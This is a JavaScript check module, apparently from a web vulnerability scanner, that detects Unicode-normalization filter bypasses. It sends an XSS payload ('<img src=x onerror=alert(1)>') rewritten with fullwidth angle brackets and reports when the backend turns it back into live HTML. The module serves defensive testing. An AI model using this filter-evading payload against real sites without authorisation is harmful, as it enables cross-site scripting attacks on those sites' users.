'use strict';

/**
 * Unicode normalization differential (WAF/filter bypass).
 *
 * A filter that only looks for ASCII `<` and `>` lets a fullwidth `＜`/`＞`
 * through. If the backend normalizes the value to NFKC before rendering it,
 * the browser receives a real tag: the filter saw a harmless compatibility
 * character, the backend produced executable markup.
 *
 * This is not "fullwidth characters are suspicious". The proof is that the
 * ASCII tag the filter would have blocked appears in the parsed response even
 * though it was never sent.
 */
const util = require('../util');

const ASCII = '<img src=x onerror=alert(1)>';
const COMPAT = ASCII.replace(/</g, '\uFF1C').replace(/>/g, '\uFF1E');

function urlFor(path, param, value) {
  return `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(value)}`;
}

module.exports = {
  id: 'unicode-normalization-bypass',
  name: 'Unicode normalization filter bypass',
  category: 'Injection',
  severity: 'High',
  description:
    'Sends a fullwidth-angle-bracket copy of an XSS payload. If the response contains the ASCII tag that was never sent and that tag is live in the parsed markup, a filter looked at the compatibility characters while the backend normalized them into executable HTML. If the raw ASCII payload is already live this is ordinary reflected XSS and the template declines to double-report it.',
  tags: ['xss', 'waf-bypass', 'unicode', 'normalization', 'parser-differential'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/norm', placeholder: '/search' },
    { name: 'param', label: 'Parameter', default: 'q', placeholder: 'q' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/norm');
    const param = String(ctx.params.param || 'q');

    /* Baseline: what the filter does with the ASCII payload. If it is already
       live, this is plain reflected XSS (xss-reflect owns it). */
    const baseline = await ctx.http(urlFor(path, param, ASCII));
    if (!baseline.ok) {
      ctx.log(`baseline request failed: ${baseline.error}`);
      return;
    }
    const baselineBody = String(baseline.body || '');
    const baselineAt = baselineBody.indexOf(ASCII);
    const baselineLive = baselineAt >= 0 && !util.inertContext(baselineBody, baselineAt, ASCII);
    if (baselineLive) {
      ctx.log('the ASCII payload is already live; this is reflected XSS, not a normalization bypass');
      return;
    }

    const res = await ctx.http(urlFor(path, param, COMPAT));
    if (!res.ok) {
      ctx.log(`compat request failed: ${res.error}`);
      return;
    }
    const body = String(res.body || '');
    const at = body.indexOf(ASCII);
    if (at < 0) {
      const reflected = body.includes(COMPAT);
      ctx.log(reflected
        ? 'the compatibility payload is echoed unchanged; the backend does not normalize it'
        : 'the compatibility payload is not reflected');
      return;
    }

    const inert = util.inertContext(body, at, ASCII);
    if (inert) {
      ctx.log(`the normalized ASCII tag appears but is inert: ${inert}`);
      return;
    }

    ctx.finding({
      severity: 'High',
      title: `Unicode normalization bypass in "${param}" (filter sees compatibility characters, backend emits ASCII)`,
      endpoint: res.url,
      param,
      payload: COMPAT,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        sent: 'fullwidth angle brackets (U+FF1C/U+FF1E)',
        received: 'ASCII <img> tag in an executable position',
        baseline: baseline.status >= 400
          ? `ASCII payload rejected with status ${baseline.status}`
          : 'ASCII payload was escaped or removed by the filter',
        parsed: 'the ASCII tag was never sent and is live in the parsed markup',
        sample: util.snippet(body, ASCII, 160),
      },
    });
  },
};